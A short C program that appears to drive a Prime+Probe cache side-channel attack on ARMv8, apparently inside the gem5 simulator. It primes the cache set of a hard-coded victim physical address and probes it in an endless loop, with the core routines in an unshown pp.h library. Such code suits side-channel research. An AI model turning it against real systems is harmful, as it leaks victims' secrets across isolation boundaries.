#include <stdio.h>
#include <unistd.h>
#include "timing.h"
#include "pp.h"
#include "m5_tools.h"

int main(int argc, char* argv[]) {
    long long unsigned start,end;
   arm_v8_timing_init();
   // printf() displays the string inside quotation
   printf("hello i'm an attack\n");
   PpCacheInfo_t ci=PpCacheInfo_ARMinit(PP_1MB,16);
   PpTask_t* ta=PpTask_init(&ci,0x6062478,PP_VICTIM_PHYS);
   PpTask_dbg(ta);
   PpTask_prime_victim(ta);
   //m5_roi();
   while(1){
        PpTask_probe_all(ta);
        //PpTask_victim_result_max_dbg(ta);
   }
   //m5_roi();
   while(1){
       start= arm_v8_get_timing();
        sleep(1);
       end= arm_v8_get_timing();
       printf("Attack : hi i'm still running %llu\n",end-start);
       
   }

   arm_v8_timing_terminate();
   return 0;
}